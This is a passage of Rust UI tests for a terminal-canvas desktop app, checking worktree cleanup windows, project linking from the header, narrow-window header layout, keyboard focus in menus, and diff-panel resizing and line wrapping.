        steps(&mut h, 2);
        assert_eq!(sets(&h), vec![true, true, false]);
        // The status bar's hooks indicator is not concerned.
        assert!(h.query_by_label("hooks").is_none());
    }
}

/// A second group, `blog`, with its own repository and a merged worktree.
fn blog_group(h: &mut Harness<'_, App>) -> String {
    let id = add_project(h, "blog", Rect::from_min_size(pos2(0.0, 700.0), Vec2::new(800.0, 400.0)));
    h.state_mut().world.projects.iter_mut().find(|p| p.id == id).unwrap().cwd = Some("/home/me/blog".into());
    let posts = protocol::Worktree { merged: Some(true), branch_deletable: true, ..worktree("/home/me/blog-posts", false, "posts") };
    let list = protocol::WorktreeList {
        key: id.clone(),
        repo: Some("/home/me/blog".into()),
        default_branch: Some("main".into()),
        worktrees: vec![worktree("/home/me/blog", true, "main"), posts],
        merged_branches: vec![],
    };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Worktrees(list))]);
    id
}

fn the_cleanup_window_follows_its_group(lang: Lang) {
    let fr = lang == Lang::Fr;
    let dir = temp_dir(if fr { "cleanup-follow-fr" } else { "cleanup-follow-en" });
    let mut h = harness_in(&dir, lang);
    let (title, button, remove, ask, delete) = if fr {
        ("Nettoyer les worktrees - shop", "Nettoyer les worktrees (1)…", "Supprimer…", "Supprimer définitivement ?", "Supprimer")
    } else {
        ("Clean up worktrees - shop", "Clean up worktrees (1)…", "Remove…", "Delete for good?", "Delete")
    };
    cleanup_window(&mut h, shop_worktrees("p-shop"), button);
    let blog = blog_group(&mut h);
    steps(&mut h, 2);
    assert!(h.query_by_label(title).is_some());

    // A confirmation up, then another group shown: the window and its confirmation go, nothing sent.
    h.get_by_label(remove).click();
    steps(&mut h, 2);
    assert!(h.query_by_label(ask).is_some());
    h.state_mut().dispatch(vec![Event::EnterSpace(blog.clone())]);
    steps(&mut h, 3);
    assert!(!h.state().worktrees.cleanup_open() && !h.state().worktrees.has_dialog());
    assert!(h.query_by_label(title).is_none() && h.query_by_label(ask).is_none());
    assert!(sent_cleanups(&h).is_empty());

    // Back in the group: closed until asked again. A removal sent, then another one shown.
    h.state_mut().dispatch(vec![Event::EnterSpace("p-shop".into())]);
    steps(&mut h, 3);
    assert!(!h.state().worktrees.cleanup_open());
    branch_menu(&mut h);
    h.get_by_label(button).click();
    steps(&mut h, 3);
    h.event(egui::Event::PointerGone);
    h.get_by_label(remove).click();
    steps(&mut h, 2);
    measured_all(&mut h, &["/home/me/shop-taxes"]);
    h.get_by_label(delete).click();
    steps(&mut h, 2);
    let removal = protocol::Cleanup::RemoveWorktree { path: "/home/me/shop-taxes".into(), delete_branch: Some("taxes".into()), ignored: seen(&[]) };
    assert_eq!(sent_cleanups(&h), vec![removal.clone()]);

    // In another group, its own window open: the answer is a toast about `shop`, not applied to
    // `blog`'s window.
    h.state_mut().dispatch(vec![Event::EnterSpace(blog)]);
    steps(&mut h, 3);
    assert!(!h.state().worktrees.cleanup_open());
    branch_menu(&mut h);
    h.get_by_label(button).click();
    steps(&mut h, 3);
    let blog_title = if fr { "Nettoyer les worktrees - blog" } else { "Clean up worktrees - blog" };
    assert!(h.query_by_label(blog_title).is_some());
    h.state_mut().dispatch(vec![cleaned(removal, Some("taxes"), None)]);
    steps(&mut h, 2);
    let done = if fr { "Supprimés : /home/me/shop-taxes et la branche taxes" } else { "Removed /home/me/shop-taxes and branch taxes" };
    assert_eq!(h.query_all_by_label(done).count(), 1, "in the toast only");
    assert!(h.query_by_label(title).is_some(), "the toast names the group");
    assert!(h.query_by_label(remove).is_some(), "blog's worktree still offered");
}

#[test]
fn the_cleanup_window_follows_its_group_fr() {
    the_cleanup_window_follows_its_group(Lang::Fr);
}

#[test]
fn the_cleanup_window_follows_its_group_en() {
    the_cleanup_window_follows_its_group(Lang::En);
}

#[test]
fn a_branch_with_no_commit_of_its_own_says_so() {
    for (lang, button, reason, not_merged) in [
        (Lang::Fr, "Nettoyer les worktrees (1)…", "pas encore de commit à elle (nouvelle branche)", "pas fusionnée dans main"),
        (Lang::En, "Clean up worktrees (1)…", "no commit of its own yet (new branch)", "not merged into main"),
    ] {
        let dir = temp_dir(&format!("cleanup-new-branch-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        let Event::Agent(AgentEvent::Worktrees(mut list)) = shop_worktrees("p-shop") else { unreachable!() };
        list.worktrees.push(protocol::Worktree { merged: None, new_branch: true, ..worktree("/home/me/shop-fresh", false, "fresh") });
        cleanup_window(&mut h, Event::Agent(AgentEvent::Worktrees(list)), button);
        assert!(h.query_by_label(reason).is_some(), "{reason} missing");
        assert_eq!(h.query_all_by_label(not_merged).count(), 1, "only invoices");
    }
}

// --- One project at a time, linked from the inside -------------------------------------------

/// Three projects in their own corner, the first one open.
fn three_projects(h: &mut Harness<'_, App>) {
    for (n, name) in ["api", "web", "db"].into_iter().enumerate() {
        add_project(h, name, Rect::from_min_size(pos2(n as f32 * 3000.0, 0.0), Vec2::new(600.0, 400.0)));
    }
    steps(h, 3);
}

fn open_project(h: &mut Harness<'_, App>, name: &str) {
    h.get_by_label(&project_row(name)).click();
    steps(h, 3);
    assert_eq!(h.state().world.space, Some(format!("p-{name}")));
}

fn close_open_project(h: &mut Harness<'_, App>, name: &str) {
    ask_to_close(h, name);
    h.get_by_label("Tout fermer").click();
    steps(h, 3);
}

fn orphan(session: &str) -> Event {
    Event::Agent(AgentEvent::Session(SessionInfo {
        session: session.into(),
        status: TermStatus::Idle,
        command: None,
        cwd: Some("/srv".into()),
        last_exit: None,
        last_duration_secs: None,
        tail: vec![],
        agent_session_id: None,
        agent_transcript: None,
        last_prompt: None,
        agent_prompt_mark: None,
        agent_turn_mark: None,
        agent_prompt_head: None,
        agent_turn_head: None,
        waiting_for: None,
        background: false,
        message_to: None,
    }))
}

#[test]
fn a_project_is_always_open_and_nothing_shows_them_all() {
    for (lang, all) in [(Lang::Fr, "Tous"), (Lang::En, "All")] {
        let dir = temp_dir(&format!("no-all-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        three_projects(&mut h);
        assert_eq!(h.state().world.space.as_deref(), Some("p-api"), "the first project opens by itself");
        assert!(h.query_by_label(all).is_none(), "no overview");
    }
}

#[test]
fn a_link_is_added_opened_and_removed_from_the_header() {
    let dir = temp_dir("link-button");
    let mut h = harness(&dir);
    three_projects(&mut h);
    h.state_mut().dispatch(vec![Event::AddWire("p-api".into(), "p-db".into())]);
    steps(&mut h, 2);
    let (chip, button) = (widget_rect(&h, &linked_chip("db")), widget_rect(&h, "Lier à un projet"));
    assert!(button.min.x > chip.max.x && (button.center().y - chip.center().y).abs() < 1.0, "at the end of the row: {chip:?} {button:?}");

    h.get_by_label("Lier à un projet").click();
    steps(&mut h, 3);
    assert!(h.query_by_label(&link_row("web")).is_some());
    assert!(h.query_by_label(&link_row("db")).is_none() && h.query_by_label(&link_row("api")).is_none(), "neither the linked one nor itself");
    h.event(egui::Event::Text("we".into()));
    steps(&mut h, 2);
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    assert!(h.state().world.wires.iter().any(|w| w.same_as("p-api", "p-web")));
    assert_eq!(h.state().world.space.as_deref(), Some("p-api"), "stays in the project");
    assert!(h.query_by_label(&linked_chip("web")).is_some());
    assert!(h.query_by_label(&link_row("web")).is_none(), "list closed");

    h.get_by_label(&linked_chip("web")).click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.space.as_deref(), Some("p-web"));
    let back = widget_rect(&h, &linked_chip("api")).center();
    right_click_at(&mut h, back);
    h.get_by_label("Retirer le lien").click();
    steps(&mut h, 3);
    assert!(h.query_by_label(&linked_chip("api")).is_none(), "linked both ways, removed from either side");
}

#[test]
fn escape_closes_the_link_list_without_linking() {
    let dir = temp_dir("link-escape");
    let mut h = harness_in(&dir, Lang::En);
    three_projects(&mut h);
    h.get_by_label("Link to a project").click();
    steps(&mut h, 3);
    assert!(h.query_by_label(&link_row("web")).is_some());
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert!(h.query_by_label(&link_row("web")).is_none());
    assert!(h.state().world.wires.is_empty());
}

#[test]
fn an_indirect_link_names_the_group_in_between() {
    for (lang, remove, through) in [(Lang::Fr, "Retirer le lien", "Relié par « web »"), (Lang::En, "Remove the link", "Linked through “web”")] {
        let dir = temp_dir(&format!("link-remove-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        three_projects(&mut h);
        h.state_mut().dispatch(vec![Event::AddWire("p-api".into(), "p-web".into()), Event::AddWire("p-web".into(), "p-db".into())]);
        steps(&mut h, 2);

        let far = widget_rect(&h, &linked_chip("db")).center();
        right_click_at(&mut h, far);
        assert!(h.query_by_label(through).is_some() && h.query_by_label(remove).is_none(), "indirect: says where it goes through");
        h.key_press(Key::Escape);
        steps(&mut h, 2);

        let near = widget_rect(&h, &linked_chip("web")).center();
        right_click_at(&mut h, near);
        h.get_by_label(remove).click();
        steps(&mut h, 3);
        assert!(h.query_by_label(&linked_chip("web")).is_none() && h.query_by_label(&linked_chip("db")).is_none(), "the rest of the chain goes with it");
        assert_eq!(h.state().world.wires.len(), 1, "web and db stay linked");
    }
}

/// Project `shop` in git, on a long branch, linked to four others (one through another).
fn crowded_header(h: &mut Harness<'_, App>) -> (String, String) {
    let name = "a-rather-long-project-name-that-never-fits".to_string();
    // Room for two linked projects next to the Layout button.
    h.set_size(Vec2::new(1480.0, 900.0));
    let (main, _) = shop_group(h);
    h.state_mut().world.projects[0].name = name.clone();
    let mut links = Vec::new();
    for (n, other) in ["billing-service", "infra", "mobile-application", "web"].into_iter().enumerate() {
        let id = add_project(h, other, Rect::from_min_size(pos2(5000.0 * (n + 1) as f32, 0.0), Vec2::new(600.0, 400.0)));
        links.push(Event::AddWire(if other == "web" { "p-infra".into() } else { "p-shop".into() }, id));
    }
    let Event::Agent(AgentEvent::Worktrees(mut list)) = shop_worktrees("p-shop") else { unreachable!() };
    list.worktrees[0].branch = Some("feature/rate-limit-for-login-and-signup-routes".into());
    links.push(Event::Agent(AgentEvent::Worktrees(list)));
    h.state_mut().dispatch(links);
    steps(h, 3);
    (name, main)
}

/// The buttons of the header, left to right.
fn header_buttons(h: &Harness<'_, App>) -> Vec<(String, Rect)> {
    use egui_kittest::kittest::NodeT as _;
    let bar = header_rect(h);
    let mut out: Vec<(String, Rect)> = h
        .query_all_by_role(egui::accesskit::Role::Button)
        .filter(|n| bar.contains(n.rect().center()))
        .map(|n| (n.accesskit_node().label().map(|l| l.to_string()).unwrap_or_default(), n.rect()))
        .collect();
    out.sort_by(|a, b| a.1.min.x.total_cmp(&b.1.min.x));
    out
}

#[test]
fn the_header_fits_a_900_point_window_with_four_links_and_a_long_branch() {
    for lang in [Lang::Fr, Lang::En] {
        let dir = temp_dir(&format!("header-narrow-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        let (name, _) = crowded_header(&mut h);
        for (width, expanded) in [(1400.0, false), (1000.0, false), (900.0, false), (900.0, true), (640.0, false), (640.0, true)] {
            h.set_size(Vec2::new(width, 700.0));
            steps(&mut h, 3);
            if expanded {
                h.get_by_label(i18n::t().expand_rail).click();
                steps(&mut h, 3);
            }
            let buttons = header_buttons(&h);
            let what = format!("{lang:?} {width} {expanded}: {buttons:?}");
            assert!(buttons.iter().all(|(_, r)| header_rect(&h).expand(0.5).contains_rect(*r) && r.width() >= 20.0), "{what}");
            assert!(buttons.windows(2).all(|w| w[0].1.max.x <= w[1].1.min.x + 0.5), "{what}");
            // Always there, whatever the width: the name, its menu, the branch, the links, the terminal.
            let has = |part: &str| buttons.iter().any(|(n, _)| n.starts_with(part));
            let t = i18n::t();
            let branch = (t.branch_button_a11y)("feature/rate-limit-for-login-and-signup-routes", "");
            for part in [&project_title(&name), &project_menu(&name), &branch, t.link_project, t.new_terminal_button, &(t.new_terminal_menu_a11y)(&name)] {
                assert!(has(part), "{part}: {what}");
            }
            let chips = buttons.iter().filter(|(n, _)| n.starts_with(&linked_chip(""))).count();
            assert!(chips <= 2 && has(&(t.more_links_a11y)(4 - chips)), "{what}");
            // The folder goes last, its menu entry stays.
            assert!(has(&(t.group_folder_a11y)(&name)) || (width, expanded) == (640.0, true), "{what}");
            if expanded {
                h.get_by_label(i18n::t().collapse_rail).click();
                steps(&mut h, 3);
            }
        }
    }
}

#[test]
fn a_name_is_typed_in_a_narrow_window_too() {
    let dir = temp_dir("rename-narrow");
    let mut h = harness(&dir);
    let (name, card) = crowded_header(&mut h);
    h.set_size(Vec2::new(640.0, 700.0));
    h.state_mut().dispatch(vec![Event::FocusCard(card.clone())]);
    steps(&mut h, 3);
    h.get_by_label("Déplier la colonne").click();
    steps(&mut h, 3);
    h.get_by_label(&project_menu(&name)).click();
    steps(&mut h, 3);
    h.get_by_label("Renommer (double-clic sur le titre)").click();
    steps(&mut h, 3);
    let field = h.get_all_by_role(egui::accesskit::Role::TextInput).map(|n| n.rect()).find(|r| r.max.y < 52.0).expect("the field is in the header");
    assert!(field.width() >= 140.0 && field.max.x <= widget_rect(&h, "Terminal").min.x, "{field:?}");
    h.event(egui::Event::Text("Boutique".into()));
    steps(&mut h, 2);
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    assert_eq!(project_name(&h, "p-shop"), "Boutique");
    assert!(h.state().cards.written(&card).is_empty(), "nothing typed in the terminal");
}

#[test]
fn the_links_left_out_are_in_the_menu_of_their_count() {
    for lang in [Lang::Fr, Lang::En] {
        let dir = temp_dir(&format!("more-links-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        crowded_header(&mut h);
        let t = i18n::t();
        let open_more = |h: &mut Harness<'_, App>, n: usize| {
            h.get_by_label(&(t.more_links_a11y)(n)).click();
            steps(h, 3);
        };
        assert!(h.query_by_label(&linked_chip("mobile-application")).is_none() && h.query_by_label(&linked_chip("infra")).is_some(), "two chips, by name");
        open_more(&mut h, 2);
        // Linked through infra: said, and nothing to remove.
        assert!(h.query_by_label(&linked_chip("web")).is_some() && h.query_by_label(&(t.remove_link_a11y)("web")).is_none());
        h.get_by_label(&(t.remove_link_a11y)("mobile-application")).click();
        steps(&mut h, 3);
        assert_eq!(h.state().world.linked_groups("p-shop").len(), 3);
        open_more(&mut h, 1);
        h.get_by_label(&linked_chip("web")).click();
        steps(&mut h, 3);
        assert_eq!(h.state().world.space.as_deref(), Some("p-web"), "{lang:?}");
        assert!(h.query_by_label(&(t.remove_link_a11y)("infra")).is_none(), "the menu closes");
    }
}

/// Every menu of the header: what is typed while it is open never reaches the terminal, and it goes
/// when another project opens.
#[test]
fn the_header_menus_keep_the_keyboard_and_close_with_the_project() {
    let dir = temp_dir("header-menus");
    let mut h = harness(&dir);
    let (name, card) = crowded_header(&mut h);
    h.state_mut().dispatch(vec![Event::FocusCard(card.clone())]);
    steps(&mut h, 45);
    let t = i18n::t();
    let menus = [
        (project_menu(&name), t.linked_folder_menu.to_string()),
        ((t.branch_button_a11y)("feature/rate-limit-for-login-and-signup-routes", ""), t.worktrees_menu.to_string()),
        ((t.more_links_a11y)(2), linked_chip("web")),
        ((t.new_terminal_menu_a11y)(&name), t.edit_templates.to_string()),
    ];
    for (button, inside) in &menus {
        let open = |h: &mut Harness<'_, App>| {
            h.get_by_label_contains(button).click();
            steps(h, 3);
            assert!(h.query_by_label(inside).is_some(), "{button} opens");
        };
        open(&mut h);
        h.event(egui::Event::Text("x".into()));
        h.step();
        h.key_press(Key::Escape);
        steps(&mut h, 3);
        assert!(h.query_by_label(inside).is_none(), "{button}: Escape closes it");
        assert!(h.state().cards.written(&card).is_empty(), "{button}: nothing typed, nothing interrupted");
        // Another project, by its shortcut.
        open(&mut h);
        ctrl_shift(&h, Key::Num3);
        steps(&mut h, 3);
        assert_eq!(h.state().world.space.as_deref(), Some("p-infra"), "{button}");
        // Or without any input: a toast, the queue...
        h.state_mut().dispatch(vec![Event::EnterSpace("p-shop".into()), Event::FocusCard(card.clone())]);
        steps(&mut h, 45);
        assert!(h.query_by_label(inside).is_none(), "{button}: not open again");
        open(&mut h);
        h.state_mut().dispatch(vec![Event::EnterSpace("p-infra".into())]);
        steps(&mut h, 3);
        assert!(!egui::Popup::is_any_open(&h.ctx), "{button}: closed with its project");
        h.state_mut().dispatch(vec![Event::EnterSpace("p-shop".into()), Event::FocusCard(card.clone())]);
        steps(&mut h, 45);
        assert!(h.query_by_label(inside).is_none(), "{button}");
    }
    assert!(h.state().cards.written(&card).is_empty());
    h.event(egui::Event::Text("ls".into()));
    steps(&mut h, 2);
    assert_eq!(h.state().cards.written(&card), b"ls", "the terminal has the keyboard again");
}

#[test]
fn a_project_without_a_folder_offers_to_link_one_and_has_no_branch() {
    for (lang, branch) in [(Lang::Fr, "Branche"), (Lang::En, "Branch")] {
        let dir = temp_dir(&format!("no-folder-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        three_projects(&mut h);
        assert!(!header_buttons(&h).iter().any(|(n, _)| n.starts_with(branch)), "{:?}", header_buttons(&h));
        h.get_by_label(&(i18n::t().group_folder_a11y)("api")).click();
        steps(&mut h, 3);
        assert!(h.query_by_label(i18n::t().link_folder).is_some(), "the picker opens");
    }
}

#[test]
fn closing_the_open_project_goes_back_to_the_last_visited_one() {
    let dir = temp_dir("close-visited");
    let mut h = harness(&dir);
    three_projects(&mut h);
    open_project(&mut h, "db");
    open_project(&mut h, "web");
    close_open_project(&mut h, "web");
    assert_eq!(h.state().world.space.as_deref(), Some("p-db"), "visited just before");
    close_open_project(&mut h, "db");
    assert_eq!(h.state().world.space.as_deref(), Some("p-api"));
    close_open_project(&mut h, "api");
    assert_eq!(h.state().world.space, None);

    // Nothing left: the empty screen offers to create a project.
    h.get_by_label("Créer un projet").click();
    steps(&mut h, 3);
    let w = &h.state().world;
    assert_eq!((w.projects.len(), w.space.as_ref()), (1, Some(&w.projects[0].id)));
    assert!(h.state().projects_editing(), "to name it");
    assert!(h.query_by_label("Créer un projet").is_none());
}

#[test]
fn a_terminal_opened_without_any_project_gets_one() {
    let dir = temp_dir("first-terminal");
    let mut h = harness_in(&dir, Lang::En);
    steps(&mut h, 2);
    assert!(h.query_by_label("Create a project").is_some());
    ctrl_shift(&h, Key::N);
    steps(&mut h, 45);
    let w = &h.state().world;
    assert_eq!((w.projects.len(), w.cards.len()), (1, 1));
    assert_eq!(w.cards[0].project.as_ref(), Some(&w.projects[0].id));
    assert_eq!(w.space.as_ref(), Some(&w.projects[0].id));
    assert_eq!(w.focused.as_ref(), Some(&w.cards[0].id), "the keyboard goes to the terminal, not to the project's name");
}

#[test]
fn orphaned_sessions_go_to_one_recovered_project_without_leaving_the_open_one() {
    let dir = temp_dir("recovered");
    let mut h = harness(&dir);
    three_projects(&mut h);
    h.state_mut().dispatch(vec![orphan("tc_one")]);
    steps(&mut h, 2);
    assert_eq!(h.state().world.space.as_deref(), Some("p-api"));
    assert!(h.query_by_label(&project_row("Terminaux retrouvés")).is_some());
    let id = h.state().world.card("one").unwrap().project.clone().unwrap();
    h.state_mut().dispatch(vec![Event::RenameProject(id.clone(), "Old stuff".into()), orphan("tc_two")]);
    steps(&mut h, 2);
    let w = &h.state().world;
    assert_eq!(w.card("two").unwrap().project.as_ref(), Some(&id), "reused even when renamed");
    assert_eq!(w.project(&id).unwrap().tiles.cards(), ["one", "two"], "each in a tile");
    assert_eq!(w.projects.len(), 4);
}

#[test]
fn a_layout_saved_on_the_overview_opens_a_project_and_loses_nothing() {
    let dir = temp_dir("old-overview");
    std::fs::create_dir_all(&dir).unwrap();
    let rect = |x: f32, w: f32| format!(r#"{{"min":{{"x":{x},"y":9000.0}},"max":{{"x":{},"y":9300.0}}}}"#, x + w);
    let project = |id: &str, x: f32| format!(r#"{{"id":"p-{id}","name":"{id}","color":[1,2,3],"rect":{},"cwd":null}}"#, rect(x, 600.0));
    let json = format!(
        r#"{{"version":2,"camera":{{"center":{{"x":0.0,"y":0.0}},"zoom":0.2}},
        "cards":[{{"id":"a","name":"a","rect":{},"cwd":null,"project":"p-api"}},{{"id":"loose","name":"loose","rect":{},"cwd":null,"project":null}}],
        "projects":[{},{}],"wires":[{{"from":"p-api","to":"p-web"}}],"space":null,
        "space_cameras":{{"":{{"center":{{"x":0.0,"y":0.0}},"zoom":0.2}}}},"changes_open":false}}"#,
        rect(9000.0, 500.0),
        rect(-9000.0, 500.0),
        project("api", 9000.0),
        project("web", 20_000.0)
    );
    std::fs::write(dir.join("layout.json"), json).unwrap();
    let mut h = harness(&dir);
    steps(&mut h, 4);
    assert_eq!(h.state().world.space.as_deref(), Some("p-api"));
    assert!(shows_project(&h, "p-api"));
    screen_of(&h, "a");
    assert!(h.query_by_label(&linked_chip("web")).is_some(), "link kept");
    h.get_by_label(&project_row("Terminaux retrouvés")).click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Fermer le terminal loose").is_some());
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn the_menus_never_take_a_terminal_out_of_every_project() {
    let dir = temp_dir("no-loose");
    let mut h = harness(&dir);
    three_projects(&mut h);
    let a = add_card(&mut h, "a", pos2(50.0, 50.0));
    steps(&mut h, 2);
    let title = screen_of(&h, &a).min + Vec2::new(150.0, 8.0);
    right_click_at(&mut h, title);
    h.get_by_label("Déplacer vers").click();
    steps(&mut h, 2);
    assert!(h.query_by_label("web").is_some() && h.query_by_label("Aucun groupe").is_none());
    h.key_press(Key::Escape);
    steps(&mut h, 2);
    let title = widget_rect(&h, &project_title("api")).center();
    right_click_at(&mut h, title);
    assert!(h.query_by_label("Fermer le projet et ses terminaux…").is_some());
    assert!(h.query_by_label("Supprimer le cadre (garde les terminaux)").is_none());
}

#[test]
fn typing_in_the_link_list_stays_out_of_the_terminal_and_the_palette_replaces_it() {
    let dir = temp_dir("link-typing");
    let mut h = harness(&dir);
    three_projects(&mut h);
    let a = add_card(&mut h, "a", pos2(50.0, 50.0));
    h.state_mut().dispatch(vec![Event::FocusCard(a.clone())]);
    steps(&mut h, 2);
    h.get_by_label("Lier à un projet").click();
    steps(&mut h, 3);
    h.event(egui::Event::Text("we".into()));
    steps(&mut h, 2);
    assert!(h.query_by_label(&link_row("web")).is_some() && h.query_by_label(&link_row("db")).is_none(), "filtered");
    assert!(h.state().cards.written(&a).is_empty(), "nothing typed in the terminal");

    // The palette's shortcut works from the list: it takes its place, and the keyboard.
    ctrl_shift(&h, Key::P);
    steps(&mut h, 3);
    assert!(h.state().jump_open() && h.query_by_label(&link_row("web")).is_none());
    h.event(egui::Event::Text("db".into()));
    steps(&mut h, 2);
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    assert_eq!(h.state().world.space.as_deref(), Some("p-db"));
}

#[test]
fn a_terminal_moved_out_of_sight_loses_the_keyboard() {
    let dir = temp_dir("move-focus");
    let mut h = harness(&dir);
    three_projects(&mut h);
    let a = add_card(&mut h, "a", pos2(50.0, 50.0));
    h.state_mut().dispatch(vec![Event::FocusCard(a.clone()), Event::AssignCard { card: a.clone(), project: "p-web".into() }]);
    steps(&mut h, 2);
    h.event(egui::Event::Text("rm".into()));
    steps(&mut h, 2);
    assert_eq!(h.state().world.focused, None);
    assert!(h.state().cards.written(&a).is_empty());
}

// --- Changes: split and line wrap ------------------------------------------------------

/// The `api` project with its Changes open on two files, and the diff of the first one.
fn changes_open(h: &mut Harness<'_, App>, diff: &str) {
    if h.state().world.project("p-api").is_none() {
        add_project(h, "api", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
        h.state_mut().world.projects[0].cwd = Some("~/api".into());
        h.state_mut().world.changes_open = true;
    }
    steps(h, 3);
    let now = tcanvas::shell::world::unix_now();
    h.state_mut().dispatch(vec![Event::Agent(changes("p-api", &[("src/main.rs", now - 60), ("src/old.rs", now - 600)]))]);
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Diff { key: "p-api".into(), file: "src/main.rs".into(), text: diff_of("src/main.rs", diff), truncated: false, problem: None })]);
    steps(h, 5);
}

const SPLIT_FR: &str = "Glisser pour redimensionner la liste et le diff · double-clic : taille par défaut";
const SPLIT_EN: &str = "Drag to resize the list and the diff · double-click: default size";

#[test]
fn the_list_and_the_diff_are_resized_by_dragging_the_line_between_them() {
    let dir = temp_dir("changes-split");
    let x;
    {
        let mut h = harness(&dir);
        changes_open(&mut h, "+new\n");
        let start = widget_rect(&h, SPLIT_FR).center();
        assert!((start.x - 288.0 - 344.0).abs() < 6.0, "344 points by default: {start:?}");
        let diff = h.get_by_label("+new").rect().min.x;
        drag(&mut h, start, start + Vec2::new(250.0, 0.0));
        x = widget_rect(&h, SPLIT_FR).center().x;
        assert!((x - start.x - 250.0).abs() < 12.0, "follows the pointer: {} -> {x}", start.x);
        assert!((h.get_by_label("+new").rect().min.x - diff - (x - start.x)).abs() < 1.0, "the diff starts further right");

        // Never out of sight, at either end.
        let at = widget_rect(&h, SPLIT_FR).center();
        drag(&mut h, at, pos2(1395.0, at.y));
        let right = widget_rect(&h, SPLIT_FR).center();
        assert!(right.x < 1400.0 - 250.0 && right.x > x, "room left for the diff: {right:?}");
        drag(&mut h, right, pos2(292.0, right.y));
        let left = widget_rect(&h, SPLIT_FR).center();
        assert!(left.x > 288.0 + 180.0 && left.x >= h.get_by_label("Fichier modifié src/main.rs").rect().max.x, "room left for the list: {left:?}");

        drag(&mut h, left, pos2(x, left.y));
        h.state_mut().save_now();
    }
    // Kept after a restart, then back to the default with a double-click.
    let mut h = harness(&dir);
    changes_open(&mut h, "+new\n");
    let split = widget_rect(&h, SPLIT_FR).center();
    assert!((split.x - x).abs() < 12.0, "{} vs {x}", split.x);
    double_click_at(&mut h, split);
    assert!((widget_rect(&h, SPLIT_FR).center().x - 288.0 - 344.0).abs() < 6.0, "back to the default");
}

fn double_click_at(h: &mut Harness<'_, App>, p: Pos2) {
    for _ in 0..2 {
        h.drag_at(p);
        h.step();
        h.drop_at(p);
        h.step();
    }
    steps(h, 3);
}

#[test]
fn long_diff_lines_wrap_inside_the_panel_on_request() {
    for (lang, wrap, split) in [(Lang::Fr, "Retour à la ligne", SPLIT_FR), (Lang::En, "Wrap", SPLIT_EN)] {
        let dir = temp_dir(&format!("changes-wrap-{lang:?}"));
        let words = format!("+{}", "some words ".repeat(30)).trim_end().to_string();
        let path = format!("+{}", "x".repeat(300));
        let diff = format!("{words}\n{path}\n+last\n");
        {
            let mut h = harness_in(&dir, lang);
            changes_open(&mut h, &diff);
            assert!(h.query_by_label(split).is_some());
            let line = h.get_by_label("+last").rect().height();
            assert!(h.get_by_label(&words).rect().height() < 1.5 * line, "off by default: one row");
            h.get_by_label(wrap).click();
            steps(&mut h, 3);
            for long in [&words, &path] {
                let r = h.get_by_label(long).rect();
                assert!(r.height() > 2.5 * line && r.max.x <= 1400.0, "{lang:?}: several rows, inside the panel: {r:?}");
            }
            assert!(h.get_by_label("+last").rect().min.y >= h.get_by_label(&path).rect().max.y, "nothing overlaps");
            h.state_mut().save_now();
        }
        let mut h = harness_in(&dir, lang);
        changes_open(&mut h, &diff);
        assert!(h.get_by_label(&words).rect().height() > 30.0, "kept after a restart");
    }
}

#[test]
fn a_long_wrapped_diff_scrolls_to_its_last_line() {
    let dir = temp_dir("changes-wrap-long");
    let mut h = harness_in(&dir, Lang::En);
    let mut diff: String = (0..500).map(|i| format!("+line {i}{}\n", " some words".repeat(i % 40))).collect();
    diff.push_str("+the end\n");
    changes_open(&mut h, &diff);
    h.get_by_label("Wrap").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("+the end").is_none(), "only the visible lines are drawn");
    let over = h.get_by_label("+line 0").rect().center();
    wheel_at(&mut h, over, -1_000_000.0);
    let end = h.get_by_label("+the end").rect();
    // Turned off and on again in the middle: the same lines stay in view.
    wheel_at(&mut h, over, 9_000.0);
    let first = |h: &Harness<'_, App>| (0..500).find(|i| h.query_by_label(&format!("+line {i}{}", " some words".repeat(i % 40))).is_some()).expect("a line in view");
    let wrapped = first(&h);
    assert!((50..480).contains(&wrapped), "in the middle: {wrapped}");
    for _ in 0..2 {
        h.get_by_label("Wrap").click();
        steps(&mut h, 5);
        assert!(first(&h).abs_diff(wrapped) <= 1, "{} vs {wrapped}", first(&h));
    }
    assert!(end.max.y <= 900.0 && end.min.y > 700.0, "at the bottom of the panel: {end:?}");
}

// --- Changes: numbered rows and the files of a commit ----------------------------------------

/// The `api` project, its Changes open on `files` (the first one touched last) and one commit, older.
/// Returns the commit's sha.
fn commit_open(h: &mut Harness<'_, App>, summary: &str, files: &[&str]) -> String {
    add_project(h, "api", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
    h.state_mut().world.projects[0].cwd = Some("~/api".into());
    h.state_mut().world.changes_open = true;
    steps(h, 3);
    send_commit(h, summary, files, 60)
}

fn send_commit(h: &mut Harness<'_, App>, summary: &str, files: &[&str], age: u64) -> String {
    let now = tcanvas::shell::world::unix_now();
    let touched: Vec<(&str, u64)> = files.iter().enumerate().map(|(i, f)| (*f, now - age - i as u64)).collect();
    let AgentEvent::Changes(mut set) = changes("p-api", &touched) else { unreachable!() };
    let sha = "3f9c2a1".repeat(6)[..40].to_string();
    set.commits = vec![protocol::CommitInfo { sha: sha.clone(), summary: summary.into(), author: "Robin Lee".into(), time: now - 3600 }];
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Changes(set))]);
    steps(h, 3);
    sha
}

/// The agent's answer about the commit: its header, its message, then `patch`.
fn answer_commit(h: &mut Harness<'_, App>, sha: &str, parents: &str, message: &str, patch: &str, truncated: bool) {
    let message: String = message.lines().map(|l| format!("    {l}\n")).collect();
    let text = format!("commit {sha}\nParents: {parents}\nAuthor: Robin Lee <robin@example.com>\nDate:   2026-01-02 03:04\n\n{message}\n---\n x | 1 +\n\n{patch}");
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Diff { key: "p-api".into(), file: sha.into(), text, truncated, problem: None })]);
    steps(h, 3);
}
